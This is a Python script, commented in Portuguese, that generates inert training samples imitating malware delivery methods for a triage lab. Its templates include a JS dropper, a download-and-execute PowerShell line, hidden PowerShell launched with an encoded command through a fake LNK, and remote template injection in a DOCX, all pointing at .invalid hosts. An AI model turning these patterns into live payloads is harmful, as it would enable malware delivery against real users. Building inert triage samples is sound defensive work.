"""Gera um conjunto de AMOSTRAS INERTES que imitam técnicas reais de entrega de malware.

Nenhuma amostra faz algo nocivo se for aberta:
  * URLs usam o domínio reservado .invalid (nunca resolve);
  * o "executável" é o lançador benigno t64.exe que acompanha o pip (distlib);
  * scripts só contêm um Echo/Write-Host; o resto é texto/comentário para a triagem achar.

Uso:  python samples/gerar_amostras.py [pasta_destino] [--eicar]
"""

from __future__ import annotations

import base64
import importlib.util
import io
import os
import random
import sys
import zipfile
from pathlib import Path


def lancador_benigno() -> bytes | None:
    spec = importlib.util.find_spec("pip")
    if not spec or not spec.origin:
        return None
    p = Path(spec.origin).parent / "_vendor" / "distlib" / "t64.exe"
    return p.read_bytes() if p.exists() else None


PS_INERTE = "Write-Host 'Amostra inerte do laboratorio Desmonta'"
PS_ENC = base64.b64encode(PS_INERTE.encode("utf-16le")).decode()

JS_DROPPER = f"""// AMOSTRA INERTE DO LABORATÓRIO DESMONTA — a única instrução real é o Echo no final.
/*
  Imitação didática de um dropper JavaScript (padrão visto em campanhas de "nota fiscal"):
  var sh = new ActiveXObject("WScript.Shell");
  var x = new ActiveXObject("MSXML2.XMLHTTP");
  x.open("GET", "http://cdn-notas.exemplo.invalid/boleto.ps1", false);
  sh.Run("powershell -nop -w hidden -ep bypass -enc {PS_ENC} ", 0);
  var k = String.fromCharCode(112,111,119,101,114,115,104,101,108,108);
  var p = "Wsc" + "ript" + ".Sh" + "ell";
*/
WScript.Echo("Amostra de laboratorio do Desmonta - nada foi executado.");
"""

PDF_JS = b"""%PDF-1.4
%\xe2\xe3\xcf\xd3
1 0 obj << /Type /Catalog /Pages 2 0 R /OpenAction 4 0 R >> endobj
2 0 obj << /Type /Pages /Kids [3 0 R] /Count 1 >> endobj
3 0 obj << /Type /Page /Parent 2 0 R /MediaBox [0 0 300 144] >> endobj
4 0 obj << /Type /Action /S /J#61vaScript /JS (app.alert\\('Amostra inerte do Desmonta'\\);) >> endobj
xref
0 5
0000000000 65535 f
trailer << /Size 5 /Root 1 0 R >>
startxref
0
%%EOF
"""

DOCX_CT = """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
<Default Extension="xml" ContentType="application/xml"/>
<Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>
<Override PartName="/word/settings.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.settings+xml"/>
</Types>"""
DOCX_RELS = """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/>
</Relationships>"""
DOCX_DOC = """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>Contrato de prestação de serviços (amostra inerte)</w:t></w:r></w:p></w:body></w:document>"""
DOCX_DOC_RELS = """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/settings" Target="settings.xml"/>
</Relationships>"""
DOCX_SETTINGS = """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<w:settings xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><w:attachedTemplate r:id="rId1"/></w:settings>"""
DOCX_SETTINGS_RELS = """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="http://modelos.exemplo.invalid/contrato.dotm" TargetMode="External"/>
</Relationships>"""

PNG_1PX = base64.b64decode(
    "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==")


def lnk_falso(alvo: str, args: str) -> bytes:
    """Cabeçalho LNK + strings UTF-16. NÃO é um atalho funcional — só imita a estrutura."""
    cab = b"L\x00\x00\x00\x01\x14\x02\x00\x00\x00\x00\x00\xc0\x00\x00\x00\x00\x00\x00F"
    cab += b"\x00" * (0x4C - len(cab))
    corpo = alvo.encode("utf-16le") + b"\x00\x00" + (" " * 60 + args).encode("utf-16le") + b"\x00\x00"
    return cab + corpo


def zip_bytes(arquivos: dict[str, bytes | str]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        for nome, conteudo in arquivos.items():
            z.writestr(nome, conteudo)
    return buf.getvalue()


def iso_bytes(arquivos: dict[str, bytes]) -> bytes | None:
    try:
        import pycdlib
    except ImportError:
        return None
    iso = pycdlib.PyCdlib()
    iso.new(interchange_level=3, joliet=3, vol_ident="DOCUMENTOS")
    for i, (nome, conteudo) in enumerate(arquivos.items()):
        iso9660 = f"/ARQ{i}.;1"
        iso.add_fp(io.BytesIO(conteudo), len(conteudo), iso9660, joliet_path="/" + nome)
    out = io.BytesIO()
    iso.write_fp(out)
    iso.close()
    return out.getvalue()


def main() -> None:
    args = [a for a in sys.argv[1:] if not a.startswith("--")]
    destino = Path(args[0] if args else Path(__file__).parent / "geradas")
    destino.mkdir(parents=True, exist_ok=True)
    random.seed(1337)
    pe = lancador_benigno()
    amostras: dict[str, bytes] = {}

    amostras["01_nota_fiscal.txt"] = "Nota fiscal 2026/0012 — valor R$ 1.250,00\nObrigado pela compra.\n".encode()
    amostras["03_boleto.pdf"] = PDF_JS
    amostras["04_pedido.zip"] = zip_bytes({"nota_fiscal_2026.js": JS_DROPPER})
    amostras["05_contrato.docx"] = zip_bytes({
        "[Content_Types].xml": DOCX_CT, "_rels/.rels": DOCX_RELS, "word/document.xml": DOCX_DOC,
        "word/_rels/document.xml.rels": DOCX_DOC_RELS, "word/settings.xml": DOCX_SETTINGS,
        "word/_rels/settings.xml.rels": DOCX_SETTINGS_RELS})
    amostras["06_foto_ferias.jpg"] = (
        "# AMOSTRA INERTE: texto PowerShell disfarçado de imagem\n"
        "$u = 'http://img.exemplo.invalid/a.ps1'\n"
        "# IEX (New-Object Net.WebClient).DownloadString($u)\n"
        f"{PS_INERTE}\n").encode()
    amostras["08_dados.bin"] = bytes(random.getrandbits(8) for _ in range(64 * 1024))
    amostras["09_entrega.zip"] = zip_bytes({"LEIA-ME.txt": "Segue o pedido em anexo.", "pedido.zip": amostras["04_pedido.zip"]})
    amostras["13_curriculo.pdf.lnk"] = lnk_falso(
        r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        f"-w hidden -ep bypass -enc {PS_ENC}")
    iso = iso_bytes({"Curriculo.pdf.lnk": amostras["13_curriculo.pdf.lnk"], "LEIA.txt": b"Abra o curriculo."})
    if iso:
        amostras["14_documentos.iso"] = iso

    if pe:
        amostras["02_fatura.pdf.exe"] = pe
        cifrado = bytes(b ^ 0x5A for b in pe)
        amostras["07_wallpaper.png"] = PNG_1PX + cifrado
        b64 = base64.b64encode(pe).decode()
        amostras["10_config.txt"] = ("[config]\nversao=2\n# AMOSTRA INERTE: lançador benigno do pip em Base64\nblob=" + b64 + "\n").encode()
    else:
        print("[!] t64.exe do pip não encontrado: amostras 02, 07 e 10 puladas")

    if "--eicar" in sys.argv:
        amostras["11_eicar.com"] = rb"X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"

    for nome, conteudo in amostras.items():
        (destino / nome).write_bytes(conteudo)
        try:
            os.chmod(destino / nome, 0o444)
        except OSError:
            pass
    print(f"[+] {len(amostras)} amostras inertes geradas em {destino}")


if __name__ == "__main__":
    main()
